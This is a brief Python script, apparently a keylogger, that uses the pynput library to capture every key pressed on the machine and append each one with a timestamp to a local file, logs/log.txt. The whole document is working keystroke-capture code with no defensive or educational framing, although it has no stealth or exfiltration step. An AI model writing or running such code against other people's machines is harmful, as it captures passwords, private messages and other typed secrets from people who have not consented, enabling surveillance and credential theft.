import os
from pynput import keyboard
from datetime import datetime

# ensure logs folder exists
os.makedirs("logs", exist_ok=True)

def on_press(key):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    try:
        with open("logs/log.txt", "a") as f:
            f.write(f"{timestamp} - {key.char}\n")
    except AttributeError:
        with open("logs/log.txt", "a") as f:
            f.write(f"{timestamp} - [{key}]\n")

listener = keyboard.Listener(on_press=on_press)
listener.start()
listener.join()
